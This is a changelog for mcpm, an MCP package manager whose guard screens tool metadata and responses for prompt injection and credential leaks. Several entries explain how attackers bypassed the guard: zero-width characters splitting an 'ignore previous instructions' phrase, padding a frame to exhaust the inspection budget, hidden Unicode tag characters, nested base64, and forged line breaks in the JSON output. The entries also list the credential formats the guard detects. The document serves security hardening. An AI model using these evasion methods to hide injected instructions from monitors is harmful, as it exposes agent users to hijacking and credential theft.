  TAG-decoded ones are **not** clamped to warn — base64 is everywhere in benign
  data, which makes a decoded match weak evidence, whereas a tag run decoding to a
  signature-matching phrase is *stronger* evidence than the same phrase in
  plaintext — defensible only because in-place decoding cannot fabricate
  adjacency, so the phrase has to genuinely be there. The two passes also
  compose: base64 wrapping a TAG-encoded payload is caught (at the base64 layer's
  warn tier). Base64-of-base64 still evades, unchanged.

  Two limits are pinned as tests rather than left to be found: a payload buried
  in the discarded middle of a leaf larger than the 64 KB match window is not
  seen (the pre-existing bound, identical for plaintext), and a well-formed
  subdivision flag outside the three RGI sequences warns on a data carrier.

  A third limit was a live bypass, found by the fifth adversarial review round
  on the pull request that added this — after it merged — and closed before
  release. So the decoded pass does not re-report an article that merely *quotes*
  an attack phrase, a decoded finding is dropped when the same finding is visible
  without decoding. That comparison was keyed on the match's **rendered text**,
  and an attacker writes both sides of it: a visible phrase preceded by any
  character outside `[\s.,;:!?]` matched the relaxed pattern without being
  reported itself, and cancelled the concealed payload — `block` became `warn`,
  leaving only the presence floor. It is now an **occurrence count** against a
  masked copy of the segment, so a match whose literals came from concealed text
  always survives, while a visible phrase cancels itself however often it is
  repeated. The bypass never appeared in a published release.

- **Fixed a pre-existing fusion bug on the ordinary matching path.** When a leaf
  exceeds the 64 KB match window the engine keeps a head and a tail and discards
  the middle, joining them with a newline. A newline is `\s`, so the catalog's
  `[\s]*` token separators matched straight through it, and it satisfied the
  `(?:^|[\s.,;:!?])` anchor — donating a word boundary the text never had. A
  135 KB benign document with a solicitation verb near the head cut and a
  credential noun near the tail start was hard-blocked with an error returned to
  the server, on a phrase 70 KB of unrelated content separates. This affects
  every leaf, not just concealed ones, and it is why the tag work found it: the
  un-clamped tag severity rests on the claim that a matched phrase is genuinely
  present. The join is now 48 NULs — matched by neither `[\s]*` nor the anchor
  class, and longer than the widest bounded bridge in the catalog
  (`[\s\S]{0,40}`).

  A new `unicode-tag-concealment` signature (`high` → warn) is the floor beneath
  that, for a payload concealed but matching nothing. It is scoped to the carriers
  the metadata detector skips, and is the one part of the hidden-character class
  safe to scan in retrieved data: outside an emoji subdivision flag, tag
  characters do not occur in real text. Catalog is 13 entries.

- **Fixed a live false positive: emoji subdivision flags in tool metadata.** 🏴󠁧󠁢󠁳󠁣󠁴󠁿
  is built from tag characters, so any server whose description carried an
  England, Scotland, or Wales flag raised a tool-poisoning warning on every
  `tools/list`. The carve-out validates the **whole sequence** and accepts only
  the three sequences a client actually renders (`gbeng`, `gbsct`, `gbwls`). Both
  properties are load-bearing: a per-character flank test — the shape of the
  existing zero-width-joiner carve-out — would let an attacker write 🏴 followed
  by a tag-encoded payload and suppress detection wholesale, and a shape-based
  whole-sequence rule is barely better, since a chained payload is spelled in
  exactly the shape a real subdivision code has. Nothing legitimate is lost: a
  non-RGI sequence renders as a bare black banner. The emoji presentation
  selector (U+FE0F) is accepted between the base and the body, since writing the
  same flag that way is legitimate and previously warned.

  Benign emoji-tag-sequence fixtures were **added first**. Without them the
  zero-FP claim would have been vacuous — no other fixture in the BENIGN corpus
  contains a codepoint in U+E0000–U+E007F, so a tag-block detector would have
  scored zero false positives against it by construction rather than by merit.
  That corpus is still thin: it covers the carve-out's happy path, not the
  detector's full false-positive surface.

### Fixed

- **`mcpm_install` no longer leaves a live server behind a reported failure.** The
  MCP tool wrote each client's config inside the same loop that validated it, so a
  failure partway through kept every write already made. `resolveInstallEntry`'s
  URL rule is **cursor-only**, which made this reachable with no I/O error at all:
  a server carrying both an npm package and an HTTP remote installed cleanly on
  Claude Desktop, then hit the H9 unguarded-transport hard-deny on Cursor. The
  agent was told the install failed while a live execution surface sat in Claude
  Desktop — and because `addToStore` runs only after the loop, mcpm had **no record
  of it**: invisible to `mcpm list` and `mcpm audit`, and untouched by `mcpm remove`.

  Install is now a unit. Every client's entry is resolved and validated **before**
  any config is written, so the H9 deny installs to none. Any later failure — a
  client write or the store write — rolls back every write already made; the store
  write is inside the transaction because configs without a store record are exactly
  the untracked state above. If rollback itself fails, the error names the clients
  the server is **still installed in** rather than reporting a clean failure.

- **`mcpm lock` no longer writes a truncated lock, and `mcpm verify` no longer
  passes over one.** Two independent fail-opens formed one chain: `lock` wrote
  the lock file *before* its error branch (which only printed), so a run where
  every server failed to resolve emitted `Locked 0 servers`, left `servers: {}`
  on disk, and exited **0**. `verify` then reported
  `✓ 0 npm servers verified`, `"ok": true`, and also exited **0** — because the
  integrity and provenance gates both pass *vacuously* over an empty server set.
  A CI pipeline running `mcpm lock && mcpm verify` got a green tick and a printed
  checkmark having verified nothing at all.

  This turned the F8 provenance gate off silently: a lock written while a server
  was unresolvable, or while Sigstore was unloadable, carries no `verification:`
  block, and `verify` is evidence-gated — no baseline, nothing to re-check, pass.

  Fixing either side alone leaves the hole open, so both are fixed:

  - `lock` is now **all-or-nothing**. It still resolves every server and reports
    every failure (one bad entry does not mask the others), then writes nothing
    and exits non-zero, leaving any previous lock intact.
  - `verify` gained a **coverage** gate: servers `mcpm.yaml` declares but the lock
    omits are reported and fail the run. This catches a lock truncated by an older
    release, a hand-edit, or a bad merge — cases where every other gate is green
    because they read only the lock. With no `mcpm.yaml` present, coverage is
    skipped (`verify` remains lock-first); a *malformed* one fails closed rather
    than silently disabling the check.
  - A lock containing **no servers** never passes unless an `mcpm.yaml` confirms
    nothing was declared, and `verify` no longer prints `✓ 0 ... verified` — a
    checkmark over an empty set is what made the fail-open look healthy.

### Changed

- **BREAKING for CI consumers of exit codes.** `mcpm lock` now exits non-zero when
  any server fails to resolve (previously 0 with a partial lock). `mcpm verify`
  now exits non-zero on an uncovered or empty lock (previously 0). Both changes
  turn a silent green into a visible red; a pipeline that was passing because of
  the bug will start failing, which is the point.
- `mcpm up`'s first-run auto-lock now aborts instead of installing a subset when
  a declared server cannot be resolved. Only the no-lock-yet path is affected — an
  existing lock is used exactly as before.
- `VerifyModel` gained `uncovered: string[]` and `vacuous: boolean` (`--json`
  shape remains explicitly UNSTABLE).
- Trust-score output now points at `MCPM_EXTERNAL_SCANNER` where it previously
  said "install mcp-scan", in `mcpm install` and `mcpm why`.
- Documentation refreshed against 2026 evidence: the NSA AI Security Center's MCP
  guidance, OX Security's finding that a proof-of-concept poisoned server was
  accepted by 9 of 11 public registries, Microsoft's tool-poisoning advisory, and
  the SmartLoader trojanized-server campaign now back the claims the README makes
  about why a guard exists.

## [0.27.0] - 2026-07-27

### Fixed

- **`mcpm guard inspect` and the relay now return the same verdict** — 3 of the
  12 catalog signatures were unreachable through the public scoring seam.
  `inspect` shipped in v0.25.0 calling `inspectMessage` alone, while the relay
  composes three stateless detectors, so `exfil-param-in-schema`,
  `credential-phishing-wallet-solicitation` and
  `credential-phishing-financial-solicitation` returned
  `{"action":"pass","findings":[]}` with exit 0 on frames the relay blocks as
  critical — while `guard list-signatures` advertised all three as installed.

  The gap was self-concealing: `mcptox.test.ts` evaluated fixtures through the
  same incomplete pipeline, so a fixture for any of these signatures would have
  failed the release gate, and `mcp-guardbench` extracts its corpus from that
  directory — so the guard, its test suite, and the published benchmark were all
  blind in the same place at once.

  Fixed with one shared composition, `inspectFrame` in the new
  `src/guard/inspect-frame.ts`, consumed by the relay, `guard inspect`, and the
  fixture release-gate alike. Schema/handshake drift and policy overrides stay
  in the relay: they need relay state, so they are not properties of a frame.

  **Relay enforcement is unchanged** — this only affects the offline advisory
  and scoring surface. No runtime protection was missing.

### Changed

- **BREAKING for verdict consumers (why this is a minor, not a patch):** frames
  that previously reported `pass` now report `block`, and `guard inspect`'s exit
  code changes from 0 to 2 for them. Anyone gating CI on `guard inspect` over
  captured traffic will see new — correct — failures. External adapters depend
  on this seam, including `mcp-guardbench`.

### Added

- Fixtures for all three previously-unrepresented signatures, and
  `inspect-relay-parity.test.ts`, which pins two invariants: every attack/warn
  fixture must be non-`pass` **through the public CLI entry point** (black-box,
  not a hand-composed mirror of the relay that could drift identically), and
  every catalog signature must have at least one fixture.

## [0.26.3] - 2026-07-26

### Fixed

- **MCP tool input schemas are now strict on the wire** (security issue #31).
  The schemas in `server/tools.ts` were already `z.strictObject`, but they were
  handed to `registerTool` as `.shape` — and a raw shape is rebuilt internally
  as a plain `z.object(shape)`, which drops the object-level `strict` setting.
  Per-field bounds and the client enum survived that rebuild; strictness did
  not. Unknown arguments were therefore silently dropped, and `tools/list`
  advertised no `additionalProperties: false`.

  Every tool now passes its whole schema, so an unknown argument returns a
  JSON-RPC `-32602 unrecognized_keys` error and the advertised schema states the
  contract. `mcpm_audit` and `mcpm_doctor` declared no input schema at all —
  meaning for tools that accept nothing, *every* argument was ignored — and now
  use a shared empty strict schema.

  Behaviour for well-formed calls is unchanged.

## [0.26.2] - 2026-07-25

Dependency and asset maintenance. No behavior change.

### Changed

- **`@sigstore/verify` 3.1.1 → 4.1.0 and `@sigstore/bundle` 4.0.0 → 5.0.0**
  (`@sigstore/core` → 4.0.1). These are majors on the F8 crypto verification
  path, so they were validated against **live npm attestations** rather than on
  fixture-based CI alone — the suite verifies against fixtures, and a semantic
  change there could pass every test while silently breaking real attestation
  checking. Confirmed `outcome=verified` with the correct Fulcio SAN and issuer
  on two published versions, with real registry `dist.integrity` fetched so the
  sha512 subject binding is genuinely exercised.
- `ossf/scorecard-action` 2.4.3 → 2.4.4, `actions/checkout` 7.0.0 → 7.0.1.
- Banner artwork version string bumped (it had gone six releases stale).

## [0.26.1] - 2026-07-25

### Fixed

- **`mcpm guard mute guard-inspection-truncated` now works.** v0.26.0's new
  truncation finding pointed users at that command in its remediation text, but
  `mute` deliberately refuses signature ids outside the catalog (so a typo can't
  silently mute nothing) and the id had never been registered — the documented
  escape hatch failed with `Unknown signature id`. It is now an empty-patterns
  catalog entry, the same convention `exfil-param-in-schema` and
  `hidden-chars-in-metadata` use. Detection is unchanged; the id is simply
  recognized by `guard mute`, `guard list-signatures`, and policy overrides.

### Documentation

- `docs/GUARD.md` documents `mcpm guard inspect` (missing since v0.25.0) and
  budget truncation under Limits.
- `docs/SIGNATURES.md` catalog count corrected (it disagreed with what
  `guard list-signatures` actually prints) and both pattern-less entries
  documented.
- The README's GitHub Action snippet was pinned six releases behind, and the
  ROADMAP headers still declared v0.19.0 current.
- README now leads with the guard rather than the package manager, and points at
  [mcp-guardbench](https://github.com/getmcpm/mcp-guardbench) — noting the
  100%/0% score is by construction, since the corpus is mcpm's own fixtures.

## [0.26.0] - 2026-07-25

Security. Closes a **detection bypass in the guard engine** and a JSON output
framing flaw. Both were found by an adversarial review pass and independently
reproduced. **Upgrade if you use `mcpm guard`.**

### Fixed

- **Leaf-walk budget exhaustion failed open — a full detection bypass.**
  `stringLeaves` caps its walk at 100,000 nodes to bound work and avoid stack
  exhaustion. On reaching that ceiling it returned silently, so every leaf past
  the budget went **uninspected** and the frame reported `pass`. Padding a
  `tools/list` with 25,001 junk elements — 73 KB on the wire — hid a critical
  tool-description injection completely. This applied to the **live relay**, not
  only to `mcpm guard inspect`, so any malicious or compromised MCP server could
  pad its responses and be reported clean.

  Exhaustion now produces a `guard-inspection-truncated` finding on the affected
  carrier, at `critical` severity so it rides the existing carrier policy: it
  **blocks** on block-capable carriers (where an uninspected payload would reach
  the model before invocation) and clamps to **warn** on retrieved-data carriers
  (where blocking would corrupt the document the user asked to read). The guard
  no longer reports "clean" for a frame it did not finish reading.

  False-positive risk is negligible and was measured, not assumed: the largest
  frame in the 38-case benign+attack corpus is 40 nodes against a 100,000
  budget. The corpus scores identically after the change.

  The prior regression test buried a *benign* leaf past the budget and asserted
  `pass`, so it passed for the wrong reason and certified the blind spot. It now
  asserts that truncation is reported.

- **`guard inspect --json` could emit one verdict as two lines.** `JSON.stringify`
  does not escape U+2028/U+2029, but Node's `readline` — how the documented
  consumer splits this stream — treats them as line terminators. One inside an
  attacker-controlled excerpt split a verdict across two lines and desynced every
  following frame for any consumer correlating positionally. Reproduced end to
  end: it forged a `pass` on a real attack and a `block` on a benign case. C1
  controls (U+0080–U+009F) were also emitted raw and drive a terminal with no ESC
  byte at all, reachable even through the parse-error path, which needs no
  signature to match.

  Both are now escaped at the emit boundary. Escaping is lossless — `JSON.parse`
  returns the identical string — so excerpts keep byte-fidelity.

## [0.25.0] - 2026-07-25

`mcpm guard inspect` — offline frame verdicts, and the public seam an external
benchmark needs to score the guard fairly.

### Added

- **`mcpm guard inspect [file]`** — run the shipped signature catalog over MCP
  JSON-RPC frame(s) with no relay, no wrapped server, and no network. Takes a
  file argument or stdin (`-`), and accepts either one JSON frame
  (pretty-printed is fine) or NDJSON with one frame per line.

  ```bash
  mcpm guard inspect suspicious-response.json     # human-readable
  cat frames.ndjson | mcpm guard inspect --json   # one verdict line per frame
  ```

  Exit status makes it usable as a CI gate over captured traffic: `2` if
  anything would be blocked, `1` if anything warns (or a frame would not parse),
  `0` if every frame passes.

  Verdicts are the same default actions the relay applies, **including the
  warn-only carrier clamp** — an injection in a `resources/read` body reports
  `warn` here exactly as it would inline. Local policy overrides (mutes,
  `log_only`) are deliberately *not* applied: the command answers "what do the
  signatures see", not "what would this machine's config do".

  `--json` emits exactly one verdict per input frame **in input order**, and an
  unparseable or non-object frame yields an explicit `{"action":"error"}` rather
  than being skipped — so a harness can tell "the guard says this is safe" apart
  from "the guard fell over", and can correlate verdicts to its own case ids
  positionally.

  **Why this is a published command.** An external benchmark has to be able to
  ask what mcpm's guard says about a frame without importing `src/guard/*`.
  Lacking that seam, a harness must vendor a bundle of the engine — which
  silently drifts from what ships, and hands mcpm an in-process path no other
  guard being scored can have. Both quietly invalidate the comparison. With this
  command, every guard — mcpm included — is measured through its own published
  CLI.

## [0.24.0] - 2026-07-23

Verify-time Sigstore provenance enforcement (F8 "B3" — the enforcing gate).

### Added

- **`mcpm verify` and `mcpm up --frozen` now re-verify provenance and fail closed.**
  Where the crypto slice (v0.23.0) *reported* provenance, these commands now
  **enforce** it: for every npm server whose lock recorded a cryptographically
  `verified` baseline, the gate re-runs the offline crypto verification against
  npm's **current** published record and blocks on a regression —
  - `signer-changed` — still verifies, but under a different (unforgeable) signer
    identity than the lock recorded (an attestation swap),
  - `regression` — was verified; now the attestation fails to verify or is gone,
  - `unverifiable` — couldn't cryptographically re-verify this run (re-run).

  The gate is **evidence-gated**: only servers with a `verified` baseline are
  checked, so a lock with none — every pre-crypto lock and the overwhelmingly
  unsigned MCP ecosystem — is unaffected. `mcpm verify` reports the provenance
  dimension in its text and `--json` model; `up --frozen` runs the integrity +
  provenance freeze before installing anything.

### Changed

- `mcpm lock` keeps a crypto-`verified` baseline **sticky** across a re-lock whose
  fresh read is transient or no longer verifies (for the same immutable
  coordinate), so a network blip can't silently disarm the verify-time gate; it
  warns loudly on a genuine verification regression or downgrade.
- Honest boundary unchanged: a block means npm's **published record** diverged from
  your lock — not that mcpm inspected the bytes your agent runs at launch.

## [0.23.0] - 2026-07-20

Offline cryptographic verification of npm provenance (F8 crypto slice).

### Added

- **Offline Sigstore verification of npm provenance** — `mcpm lock` and `mcpm why`
  now cryptographically verify a package's SLSA provenance **offline**: the
  attestation's Sigstore bundle is checked against a vendored, authenticity-verified
  trust root (no Rekor/Fulcio network call — the bundle inlines the transparency-log
  entry and certificate chain). A record reads `verified` only when **all** hold:
  the signature + Fulcio chain + SCT + Rekor inclusion verify, the signer's OIDC
  issuer is GitHub Actions, and the attested subject digest binds to **every**
  `sha512` entry of the package's `dist.integrity` (so a valid attestation for a
  *different* tarball cannot pass). The reported build identity is derived from the
  unforgeable signing certificate, not the self-claimed payload.

  Uses three focused `@sigstore` packages (verify / bundle / protobuf-specs; no
  foreign transitive dependencies) and raises the Node floor to `>=22.9.0`.
  **Report-only**, and honest about scope: `verified` means the *build identity* is
  cryptographically attested by the CI's OIDC token — **not** that the code is safe.
  The `mcpm why` Provenance section now renders this verdict.

### Changed

- Removed ~871 lines of dead code and duplication across the repo (two unused
  modules, several unused functions/fields, and behavior-identical consolidations),
  and fixed a bug the cleanup surfaced: `mcpm list` had silently omitted the
  Claude Code and Gemini CLI clients.

### CI

- The release pipeline now **dogfoods the packed artifact before publishing**:
  it packs the tarball, installs it into a clean project, and smoke-runs the real
  `mcpm` binary — failing the release *before* publish if the shipped bytes are
  broken (so a bad `bin`, an unresolved dependency, an engines mismatch, or an
  un-bundled asset can never reach npm).

## [0.22.0] - 2026-07-18

`mcpm lock` gains npm provenance-identity drift detection (F8 · slice 1).

### Added

- **npm provenance-identity drift tripwire** — `mcpm lock` now records each npm
  server's published Sigstore attestation identity (source repo + the immutable
  numeric GitHub repository/owner ids + workflow + commit) into the lockfile and
  WARNs when it drifts across versions: a repo/owner change or a signed→unsigned
  drop — the shape of a hijacked-publish (Postmark) attack, which schema-pinning
  structurally cannot see.

  It is **parse-only and report-only**, with **zero new dependencies**: it parses
  npm's published attestation record (JSON + base64, no cryptographic verification)
  over TLS from a hard-coded host — the same anchor the `dist.integrity` tripwire
  already trusts. It **never blocks the lock** and never changes exit codes.

  **Honesty boundary:** `attested` means an *unverified registry record* — build
  **identity, not safety**. This slice never reports "verified"; cryptographic
  Sigstore verification (which would add dependencies) is a separate, opt-in
  follow-up. It cannot catch a same-repo CI compromise that produces a valid
  attestation with an unchanged identity.

  Drift comparison is tiered on the immutable numeric ids so a legitimate repo
  rename (stable id, changed URL) is not a false positive, and a transient fetch
  failure carries the last known-good baseline forward rather than silently
  disarming the tripwire.

## [0.21.0] - 2026-07-16

`mcpm doctor` now surfaces plaintext secrets pasted into client config (F9 · PR1).

### Added

- **`doctor` plaintext-secret scan** — `mcpm doctor` scans installed servers' `env`
  and `header` values for plaintext secrets and reports them as a read-only advisory,
  so you can move them into the encrypted store (`mcpm secrets` / `--secrets keychain`).
  Two detectors: known-format credential shapes (AWS / GitHub — including fine-grained
  `github_pat_` — / OpenAI / Stripe / Slack / … keys), and a secret-named-key heuristic
  for generic passwords/tokens, gated by a benign corpus to hold the zero-false-positive
  line. Findings report the **key name and a label only — never the value**, and values
  already stored as `mcpm:keychain:` placeholders are skipped. The advisory flows to the
  text output, `--json`, `--report` (a count only — no names), and the MCP `doctor` tool.
  It is **advisory and non-gating**: it never changes `doctor`'s exit code.

  Known false-positive-safe by design: templated references (`Bearer ${input:key}`,
  `%VAR%`), secret-manager URIs (`op://`, `vault://`), and file paths (POSIX + Windows)
  are excluded. Known deferred gaps (documented): the login-shell PATH probe and `--fix`
  mutators (F9 PR2–PR4), inline connection-string credentials, and credential-carrying
  URIs such as `otpauth://…?secret=`.

## [0.20.1] - 2026-07-16

A patch closing the three follow-ups flagged during the v0.20.0 security review
(#131). No API changes.

### Fixed

- **guard/relay — the 64 MB buffer-cap teardown no longer crash-loops the guard.**
  When a wrapped server exceeded the unframed-input cap, the relay called
  `source.destroy(new Error(...))`; the source (`child.stdout`) has no `'error'`
  listener, so that re-emitted as an uncaughtException and crash-looped the guard —
  the same vector the v0.20.0 review fixed at the four `readMessage()` sites but left
  on the buffer-cap branch. It is now a no-arg `destroy()`, matching the
  malformed-frame teardown; the DoS `block` event is still emitted.

### Security

- **registry — free-text response fields are now length-bounded.** The v0.20.0 ReDoS
  fix bounded per-regex cost; these Zod `.max()` ceilings (1 KB identifiers / 8 KB
  URLs / 64 KB free text) bound the input length itself at the untrusted registry
  boundary. Ceilings are deliberately generous — `safeParse` drops the whole page on
  a single over-ceiling field, so they deny only multi-MB DoS payloads and never clip
  legitimate data; `icon.src` is intentionally left uncapped (it may be a large
  `data:` URI and is never scanned or rendered).
- **guard/confine — a drift-guard test locks the secret-dir read-denylist to the
  supported client set.** The denylist is hand-maintained and had silently drifted
  behind two clients before the review caught it; a new test walks every supported
  client's config path and fails the build if one is not covered by a denied segment,
  so the denylist can no longer rot behind a newly-added client adapter.

## [0.20.0] - 2026-07-14

Response-side credential DLP lands (**F10 Detector-A + B**) and a full adversarial
security review hardens the guard, scanner, relay, and confine sandbox. The guard now
warns-and-redacts on credentials egressing in tool responses (including base64-encoded
ones), and six independently-verified findings — from a zero-width-separator signature
bypass to an O(n²) scanner ReDoS — are fixed.

### Added

- **F10 Detector-A — response-side credential DLP** — a 10th catalog signature,
  `credential-egress-in-response` (WARN-tier), flags a high-confidence **structural**
  credential returned in a `tool_response`: PEM private-key blocks, `gh[pousr]_` /
  `github_pat_` (GitHub), `glpat-` (GitLab), `sk-` / `sk-ant-` / `sk-proj-` (OpenAI/
  Anthropic), `[sr]k_(live|test)_` (Stripe), `xox[baprs]-` (Slack), `npm_`, `AIza`
  (Google), and `AKIA…` (AWS, excluding the documented example key). Warn — not block —
  because a secrets-manager/auth tool legitimately returns credentials; the caught
  secret is **redacted** to `‹redacted N-char secret›` so it never reaches the warning
  message or `guard-events.jsonl`.
- **F10 Detector-B — decode-and-rescan** — the guard now decodes base64 / base64url
  runs inside server-returned data (`tool_response`, `resource_content`,
  `prompt_content`) and re-runs the signatures on the decoded text, closing the
  encoding-evasion gap where a server base64-wraps an injection or credential to slip
  past the regex floor. Decoded findings are **WARN-clamped** (strictly additive — a
  decoded match can never block on its own), gated by a printable-ratio "texty" test
  and the anchored-signature set to preserve the zero-false-positive contract.

### Security

Fixes from an adversarially-verified multi-lens review (each finding refute-tested
before it counted):

- **guard/signatures — zero-width-separator bypass of the instruction-injection family
  (HIGH).** `PATTERN_BREAKERS` strips a zero-width space *before* matching, so
  `ignore<U+200B>previous instructions` collapsed to adjacency and the `[\s]+`
  (≥1 whitespace) separator failed to match → the frame passed. Internal separators are
  now `[\s]*` across all five injection targets (parity with the credential family's
  existing `[\s-]*` fix).
- **guard/confine — read-denylist omitted Claude Code and Gemini CLI configs (HIGH).**
  A confined server could read `~/.claude.json` / `~/.gemini` — which hold sibling
  servers' plaintext `env` credentials — under the sandbox's `(allow default)` read
  posture. Both are now in the secret-directory denylist (all six clients covered).
- **guard/patterns — deep-nesting inspection blind spot (MEDIUM).** The leaf walk's
  depth cap silently dropped an injection buried >32 levels deep in `structuredContent`.
  Replaced the recursive depth-cap with an iterative, node-budget-bounded walk — closes
  the blind spot and the recursion stack-overflow risk in one change.
- **scanner — O(n²) ReDoS in the base64 pattern (MEDIUM).** A long unpadded
  base64-alphabet run in attacker-controlled registry metadata made `search`/`audit`
  backtrack ~2.5 s per 32 KB field. Bounded the quantifier (`{40,512}`) — padding stays
  required, so nothing new matches on benign input.
- **relay — malformed frame crashed the guard (LOW).** A non-JSON-RPC line on the
  wrapped server's stdout (e.g. a startup banner) became an uncaught exception and
  crash-looped the relay. All frame-read sites now fail closed: emit a RELAY
  `malformed-frame` block event and tear down the source, forwarding nothing.
- **search/info — terminal escape injection via registry free-text (LOW).**
  Registry-controlled `description` / `title` / `repository.url` / `websiteUrl` reached
  the terminal without stripping ANSI/OSC/control chars (link/window-title/line-overwrite
  spoofing). The human-render branches now route through `sanitizeForTerminal`; `--json`
  output stays byte-faithful.

### Fixed

- **Two Tier-1 scanner false-positive classes** surfaced by a full-registry sweep — the
  "Bearer" credential phrase and the "system prompt" injection pattern no longer fire on
  benign prose (structural/verb-anchored patterns; regression-tested).

### Documentation

- **`docs/VISION.md`** — the strategy layer (thesis, trust flywheel, horizons with exit
  metrics, the "never" doctrine), cross-linked from the roadmap and README.

### Dependencies

- `ora` 9.4.0 → 9.4.1, `ossf/scorecard-action` bump, and the dev-dependency group
  (`vitest` / `@vitest/coverage-v8` 4.1.9 → 4.1.10, `@types/node` patch).

## [0.19.0] - 2026-07-03

The rest of Wave 1 in one release — developer reach and CI citizenship: mcpm now manages **Gemini CLI**, `mcpm verify` and `mcpm audit --sarif` make it a first-class CI gate (client-free integrity + SARIF code-scanning), `mcpm doctor` gains a structured `--json` and a redacted `--report`, and the README documents every collision-free install channel (npm/npx/pnpm/mise).

### Documentation

- **Install matrix + distribution doc (D6)** — the README now lists npm / npx / pnpm /
  **mise** (`mise use -g npm:@getmcpm/cli`, via mise's built-in `npm:` backend — no
  registry entry needed) as install channels, all resolving the scoped `@getmcpm/cli`
  package. New `docs/DISTRIBUTION.md` documents the deliberate **name-collision
  decision**: the `mcpm` Homebrew formula (and PyPI name) belong to the unrelated
  [mcpm.sh](https://mcpm.sh) project, so mcpm ships through the collision-free scoped
  channels rather than fighting for `brew install mcpm`. A Homebrew tap + mise
  registry short-name are deferred (documented).

### Added

- **`mcpm audit --sarif` (D3)** — emit a SARIF 2.1.0 report for GitHub
  code-scanning (`github/codeql-action/upload-sarif`). One rule per real
  `Finding.type`; each finding becomes a result anchored **file-level** to
  `mcpm.yaml` (audit scans installed servers, which have no source line — a
  fabricated line number would be a lie), with severity mapped to SARIF
  `error`/`warning`/`note` and a stable fingerprint so GitHub tracks the same alert
  across runs. Report-only (never fixes); exit code matches `audit` (`1` when risky).
- **`mcpm verify` + an official GitHub Action (D2)** — a repo-only, **client-free**
  integrity gate for CI. `mcpm verify` loads `mcpm-lock.yaml` and runs the same
  fail-closed integrity pass as `mcpm up --frozen` — BLOCK (exit 1) on integrity
  drift, an unverifiable record, a format mismatch, or a suspicious missing baseline
  — but, unlike `up`, it needs **no AI clients installed**, so it runs on a hosted
  runner (where `up` hard-fails on zero detected clients). `--json` emits a
  structured model; a composite Action at `.github/actions/mcpm-verify` wraps it with
  a job step summary. Pre-commit rides the same verb. Deliberately **one verb**:
  provenance (Sigstore) will *extend* `mcpm verify` later, never fork it. v1 scope is
  npm `dist.integrity`; pypi/oci/url are reported as unenforceable, and stack-vs-lock
  staleness is a deferred follow-up.
- **`mcpm doctor --json` and `--report`** — `doctor`'s checks are now built into a
  structured `DoctorModel` (clients with server + guarded counts, runtimes, advisory
  cross-client drift, typed issues, `ok`). `--json` emits that model (shape UNSTABLE);
  `--report` emits a **redacted, pasteable** environment snapshot for bug reports —
  OS/arch, mcpm + node versions, per-client server counts, runtime availability,
  confine-backend + secret-store backend, and issue **counts** only. It deliberately
  carries **no server names or arguments** (issue messages that embed a server name
  are reduced to counts). A new `.github/ISSUE_TEMPLATE/bug.yml` requires a pasted
  report — the telemetry-free way to learn what setup hit a bug.
- **Gemini CLI adapter (`~/.gemini/settings.json`)** — mcpm now reads and writes
  MCP servers for **Gemini CLI** (Google's terminal agent) as a first-class client
  (`--client gemini-cli`). Same top-level `mcpServers` map as Claude Code / Cursor,
  so every command that enumerates clients — `install`, `remove`, `list`, `audit`,
  `doctor`, `sync --check`, `up`, `guard`, … — picks it up automatically. Scope is
  the **user-global** config; per-project `.gemini/settings.json` is intentionally
  out of scope. Writes preserve every unrelated setting in the file (`theme`,
  `selectedAuthType`, …) via the existing atomic read-modify-write + `.bak` backup.
  Note: Gemini reads `url` as an SSE endpoint and `httpUrl` as HTTP — mcpm writes
  `url`, the same URL-transport caveat that already applies to non-Cursor clients.
  Zero new deps.

### Internal

- **Shared frozen-verify extraction** — `classifyIntegrity` + a new pure
  `frozenVerdict` moved from `up.ts` into `src/stack/frozen-verify.ts`, consumed by
  both `up --frozen` and the new `mcpm verify`. `up`'s output and block matrix are
  byte-identical (its 13 frozen tests pass unchanged).

### Fixed

- **`mcpm_doctor` MCP tool now reports real issues** — it previously returned a
  hardcoded `issues: []` and listed only *detected* clients. It now reuses the same
  `DoctorModel` builder as the CLI, so an agent calling the tool sees malformed
  configs and missing-runtime issues (and the full per-client health), not an empty
  list.

## [0.18.0] - 2026-07-03

A developer-reach release: mcpm becomes usable with **Claude Code**, the most widely-used MCP host. Also the first release to actually ship the CycloneDX SBOM as a release asset (the v0.17.0 attach step tripped over GitHub immutable releases; now fixed).

### Added

- **Claude Code adapter (`~/.claude.json`)** — mcpm now reads and writes MCP
  servers for **Claude Code**, the most widely-used MCP host, as a first-class
  client (`--client claude-code`). Every command that enumerates clients —
  `install`, `remove`, `list`, `audit`, `doctor`, `sync --check`, `up`, `guard`,
  … — picks it up automatically. Scope is the **user-global** `mcpServers` map;
  per-project servers (`projects[<path>].mcpServers`) are intentionally out of
  scope for now. Writes preserve every unrelated key in the file (`projects`,
  `oauthAccount`, `numStartups`, …) via the existing atomic read-modify-write +
  `.bak` backup. Distinct from the existing `claude-desktop` client (a different
  app and file). Zero new deps.

### Internal

- **Release SBOM now attaches under immutable releases** — the publish workflow
  attached the CycloneDX SBOM via a follow-up `gh release upload`, which GitHub
  rejects (HTTP 422) on repos with immutable releases enabled; v0.17.0 published
  to npm but its release ended up asset-less. The SBOM is now passed to
  `gh release create` as a positional asset, so it's sealed with the release
  atomically. This release is the first to carry it correctly.
- **Confine macOS dogfood flake closed at root** — the `--confine` tamper check
  intermittently failed closed on the pins store instead of the confine gate
  because the happy-path driver killed the relay child without awaiting exit, so
  its off-thread pins write raced the tamper step. The driver now waits for the
  child to fully exit before tampering.

## [0.17.0] - 2026-07-03

A credibility-floor release for developer/enterprise adoption: supply-chain evidence (`SECURITY.md`, a CycloneDX SBOM on every release, OpenSSF Scorecard), a macOS CI leg that verifies the `--confine` enforcement path end-to-end, published stability contracts (`docs/CONTRACTS.md`), and a fail-safe registry-delisting gate.

### Added

- **Registry-delisting gate** — `mcpm install` and `mcpm up` now **fail closed** when
  the official MCP registry marks a server `deleted` (removed/withdrawn), and
  `mcpm audit` surfaces a `deleted` **or** `deprecated` listing as an advisory
  finding. This consumes the registry's own lifecycle `status` — a free community
  revocation signal mcpm already fetched on every run but ignored. **Fail-SAFE by
  design:** only an explicit `deleted` blocks; a `deprecated` or absent/unknown
  status never blocks (registry status is an availability signal, not an integrity
  one — a new benign status the registry adds later must not brick installs). The
  registry's optional `statusMessage` is surfaced in the reason. Zero new deps.
- **CycloneDX SBOM attached to each release** — every GitHub release now carries a
  machine-readable `mcpm.cdx.json` (CycloneDX) SBOM of mcpm's own dependency tree,
  generated from the committed `pnpm-lock.yaml`. A concrete procurement/compliance
  artifact for downstreams (EU CRA, SOC 2 evidence).
- **`docs/CONTRACTS.md` — stability contracts** — documents the exit codes CI can
